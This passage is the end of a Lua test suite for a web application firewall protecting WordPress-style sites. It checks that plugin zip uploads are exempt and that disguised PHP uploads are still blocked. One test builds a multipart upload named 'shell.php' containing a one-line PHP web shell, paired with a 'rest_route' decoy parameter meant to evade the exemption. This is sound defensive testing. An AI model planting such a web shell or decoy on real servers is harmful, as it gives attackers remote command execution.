  check(ok_ep(U, A, big, hd(big), F("enc=mp bytes=80200 n=3 closed=1 past=1 F:pluginzip:.zip:application/zip:zip:80016~av F:x:.php:-:php:30!php_tag")) == false,
        "the facts list a .php after the zip: not exempt")
  check(ok_ep(U, A, big, hd(big), F("enc=mp bytes=80200 n=3 closed=1 past=0 F:pluginzip:.zip:application/zip:zip:80016~av drop=1 hidden=0")) == false,
        "the facts dropped a part: not exempt")
  check(ok_ep(U, A, big, hd(big), F("enc=mp bytes=80200 n=2 closed=0 past=0 F:pluginzip:.zip:application/zip:zip:80016~av")) == false,
        "the facts not closed: not exempt")
  check(ok_ep(U, A, big, hd(big), F("enc=mp bytes=900 n=1 closed=1 past=0 F:pluginzip:.zip:image/gif:php:900~mm!php_tag")) == false,
        "a .zip that is not a zip (~mm): not exempt")
  check(ok_ep(U, A, big, hd(big), F("enc=ue bytes=20 n=1 closed=1 past=0 f:action:-:-:text:6")) == false,
        "the facts: not multipart: not exempt")
  check(ok_ep("/wp-admin/update.php", A, pb, hd(pb), nil) == true, "root installer: no body check (unchanged)")
  check(ok_ep("/el/wp-json/code-snippets/v1/snippets", "", "{}", {}, nil) == true, "/el/ REST: no body check")
  local sub = req(zb, U, MP)
  sub.args = A; sub.raw_uri = U .. "?" .. A; sub.headers["content-length"] = tostring(#zb)
  hit, reason, _, _, _, rid = waf.check(sub)
  check(not (hit and (rid == 402 or rid == 415)), "/wp/ plugin installer upload: no 402 / 415 (got " .. tostring(reason) .. ")")
  local shop = req(pb, "/shop/wp-admin/update.php", MP)
  shop.args = A; shop.raw_uri = "/shop/wp-admin/update.php?" .. A; shop.headers["content-length"] = tostring(#pb)
  hit, reason, _, _, _, rid = waf.check(shop)
  check(hit and (rid == 401 or rid == 402 or rid == 415), "/shop/ update.php with a .php file: still blocked (got " .. tostring(rid) .. " " .. tostring(reason) .. ")")
  sub.uri = "/wp/wp-admin/admin-ajax.php"; sub.raw_uri = "/wp/wp-admin/admin-ajax.php?" .. A
  hit, reason, _, _, _, rid = waf.check(sub)
  check(hit and (rid == 402 or rid == 415), "the same zip to /wp/ admin-ajax: 402 / 415 (got " .. tostring(rid) .. " " .. tostring(reason) .. ")")
  local oc = req("--b\r\nContent-Disposition: form-data; name=\"file\"; filename=\"shell.php\"\r\nContent-Type: application/octet-stream\r\n\r\n<?php system($_GET[c]); ?>\r\n--b--\r\n",
                 "/index.php", "multipart/form-data; boundary=b")
  oc.args = "route=tool/upload&rest_route=/code-snippets/x"; oc.raw_uri = "/index.php?" .. oc.args
  local saved = waf.get_config().rule_upload_filename
  waf.set_rule("rule_upload_filename", "block")
  hit, reason, _, action, _, rid = waf.check(oc)
  waf.set_rule("rule_upload_filename", saved)
  check(hit and action == "block", "OpenCart upload + rest_route decoy: still blocked (got " .. tostring(rid) .. " " .. tostring(reason) .. ")")
  -- Source order: 415 and 417 are recorded after 332.
  local src = io.open("configs/lua/cfm_waf.lua"):read("*a")
  local at332 = src:find("RULE_IDS.rule_php_code_args)", 1, true)
  local at415 = src:find("RULE_IDS.rule_upload_content_deep)", 1, true)
  local at417 = src:find("RULE_IDS.rule_php_webshell_body_deep)", 1, true)
  check(at332 and at415 and at417 and at332 < at415 and at332 < at417, "415 / 417 recorded after 332")
end

-- ── Disabled ───────────────────────────────────────────────────────────────
set_only({ rule_php_webshell_body = "challenge_v2", rule_php_webshell_body_deep = "disabled" })
clean(req(editor_save(PLUGIN_HEAD .. INJECTION .. PLUGIN_TAIL)), "417 disabled")

if fails > 0 then
  io.stderr:write(fails .. " failure(s)\n")
  os.exit(1)
end
print("cfm_waf_php_body_deep_test: OK")
